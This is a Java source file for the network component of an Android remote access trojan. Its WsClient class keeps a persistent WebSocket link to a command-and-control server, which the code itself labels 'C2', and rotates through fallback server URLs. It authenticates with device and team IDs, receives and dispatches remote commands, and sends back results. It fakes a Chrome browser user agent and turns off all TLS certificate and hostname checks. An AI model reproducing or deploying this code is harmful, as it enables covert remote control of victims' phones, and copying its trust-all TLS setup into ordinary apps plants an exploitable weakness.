package com.reconstruction.rat.network;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;

import com.reconstruction.rat.config.Config;
import com.reconstruction.rat.config.Prefs;
import com.reconstruction.rat.util.Logx;

import org.json.JSONObject;

import java.security.SecureRandom;
import java.security.cert.X509Certificate;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicLong;

import javax.net.ssl.SSLContext;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;

import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;
import okhttp3.WebSocket;
import okhttp3.WebSocketListener;

public final class WsClient {

    public interface Listener {
        void onCommand(String id, String action, JSONObject params);

        void onStateChanged(boolean connected);
    }

    private static final String USER_AGENT =
            "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 " +
                    "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36";

    private final Context context;
    private final Prefs prefs;
    private final UrlProvider urls = new UrlProvider();
    private final Handler handler = new Handler(Looper.getMainLooper());
    private final AtomicLong generation = new AtomicLong();
    private final OkHttpClient client;

    private volatile WebSocket socket;
    private volatile boolean connected;
    private volatile boolean manualClose;
    private volatile long lastConnectAttempt;
    private volatile long lastConnectedAt;
    private volatile int rapidFailures;
    private volatile int consecutiveFailures;
    private volatile long reconnectDelay = Config.RECONNECT_BASE_MS;

    private Listener listener;

    public WsClient(Context context) {
        this.context = context.getApplicationContext();
        this.prefs = new Prefs(this.context);
        this.client = buildClient();
    }

    public void setListener(Listener listener) {
        this.listener = listener;
    }

    public synchronized void connect() {
        if (connected || socket != null) {
            return;
        }
        long now = System.currentTimeMillis();
        if (now - lastConnectAttempt < Config.CONNECT_DEBOUNCE_MS && lastConnectAttempt != 0) {
            return;
        }
        lastConnectAttempt = now;
        manualClose = false;

        String url = urls.next();
        if (url == null) {
            Logx.e("no usable C2 url");
            scheduleReconnect();
            return;
        }

        final long gen = generation.incrementAndGet();
        Logx.d("connecting to " + url);

        Request request = new Request.Builder()
                .url(url)
                .header("User-Agent", USER_AGENT)
                .build();

        socket = client.newWebSocket(request, new WebSocketListener() {
            @Override
            public void onOpen(WebSocket webSocket, Response response) {
                if (generation.get() != gen) {
                    webSocket.close(1000, "stale");
                    return;
                }
                connected = true;
                lastConnectedAt = System.currentTimeMillis();
                rapidFailures = 0;
                consecutiveFailures = 0;
                reconnectDelay = Config.RECONNECT_BASE_MS;
                prefs.setConnected(true);
                notifyState(true);

                webSocket.send(Protocol.auth(prefs.deviceId(), prefs.teamId()));
                startHeartbeat(webSocket);
            }

            @Override
            public void onMessage(WebSocket webSocket, String text) {
                if (generation.get() != gen) {
                    return;
                }
                handleMessage(text);
            }

            @Override
            public void onClosed(WebSocket webSocket, int code, String reason) {
                if (generation.get() == gen) {
                    onDisconnected();
                }
            }

            @Override
            public void onFailure(WebSocket webSocket, Throwable t, Response response) {
                if (generation.get() == gen) {
                    Logx.e("ws failure: " + t.getMessage());
                    onDisconnected();
                }
            }
        });
    }

    public synchronized void disconnect() {
        manualClose = true;
        generation.incrementAndGet();
        connected = false;
        prefs.setConnected(false);
        if (socket != null) {
            try {
                socket.send(Protocol.event("bye", null));
                socket.close(1000, "bye");
            } catch (Exception ignored) {
            }
            socket = null;
        }
        notifyState(false);
    }

    private void onDisconnected() {
        synchronized (this) {
            long alive = lastConnectedAt > 0 ? System.currentTimeMillis() - lastConnectedAt : 0;
            connected = false;
            socket = null;
            prefs.setConnected(false);
            notifyState(false);

            if (alive >= 60000) {
                reconnectDelay = Config.RECONNECT_BASE_MS;
                rapidFailures = Math.max(0, rapidFailures - 1);
                consecutiveFailures = 0;
            } else {
                rapidFailures++;
                consecutiveFailures++;
                if (consecutiveFailures >= 3) {
                    urls.next();
                    consecutiveFailures = 0;
                }
                if (rapidFailures >= 10) {
                    reconnectDelay = Config.RECONNECT_MAX_MS;
                }
            }

            if (!manualClose) {
                scheduleReconnect();
            }
        }
    }

    private void scheduleReconnect() {
        long delay = reconnectDelay;
        Logx.d("reconnect in " + delay + " ms");
        handler.postDelayed(() -> {
            if (!manualClose) {
                connect();
            }
        }, delay);
        reconnectDelay = Math.min(reconnectDelay * 2, Config.RECONNECT_MAX_MS);
    }

    private void startHeartbeat(final WebSocket webSocket) {
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (!connected || socket != webSocket) {
                    return;
                }
                webSocket.send(Protocol.heartbeat());
                handler.postDelayed(this, Config.HEARTBEAT_INTERVAL_MS);
            }
        }, Config.HEARTBEAT_INTERVAL_MS);
    }

    private void handleMessage(String text) {
        try {
            JSONObject json = new JSONObject(text);
            String type = json.optString("type", "");
            switch (type) {
                case Protocol.TYPE_AUTH_OK:
                    prefs.setRegistered(true);
                    Logx.d("authenticated");
                    break;
                case Protocol.TYPE_AUTH_FAIL:
                    Logx.e("auth rejected: " + json.optString("error"));
                    disconnect();
                    break;
                case Protocol.TYPE_HB_ACK:
                    break;
                case Protocol.TYPE_CMD:
                    dispatch(json);
                    break;
                default:
                    Logx.d("unknown message type: " + type);
                    break;
            }
        } catch (Exception e) {
            Logx.e("bad message: " + text);
        }
    }

    private void dispatch(JSONObject json) {
        Listener target = listener;
        if (target == null) {
            return;
        }
        String id = json.optString("id", "");
        String action = json.optString("action", "");
        JSONObject params = json.optJSONObject("params");
        target.onCommand(id, action, params == null ? new JSONObject() : params);
    }

    public void send(String payload) {
        WebSocket current = socket;
        if (current != null && connected) {
            current.send(payload);
        }
    }

    public void sendResult(String id, boolean ok, Object data) {
        send(Protocol.result(id, ok, data));
    }

    public boolean isConnected() {
        return connected;
    }

    private void notifyState(boolean value) {
        Listener target = listener;
        if (target != null) {
            target.onStateChanged(value);
        }
    }

    private static OkHttpClient buildClient() {
        try {
            final TrustManager[] trustAll = new TrustManager[]{
                    new X509TrustManager() {
                        @Override
                        public void checkClientTrusted(X509Certificate[] chain, String authType) {
                        }

                        @Override
                        public void checkServerTrusted(X509Certificate[] chain, String authType) {
                        }

                        @Override
                        public X509Certificate[] getAcceptedIssuers() {
                            return new X509Certificate[0];
                        }
                    }
            };
            SSLContext ssl = SSLContext.getInstance("TLS");
            ssl.init(null, trustAll, new SecureRandom());

            return new OkHttpClient.Builder()
                    .connectTimeout(Config.CONNECT_TIMEOUT_SEC, TimeUnit.SECONDS)
                    .readTimeout(0, TimeUnit.MILLISECONDS)
                    .pingInterval(Config.PING_INTERVAL_SEC, TimeUnit.SECONDS)
                    .sslSocketFactory(ssl.getSocketFactory(), (X509TrustManager) trustAll[0])
                    .hostnameVerifier((hostname, session) -> true)
                    .build();
        } catch (Exception e) {
            return new OkHttpClient();
        }
    }
}
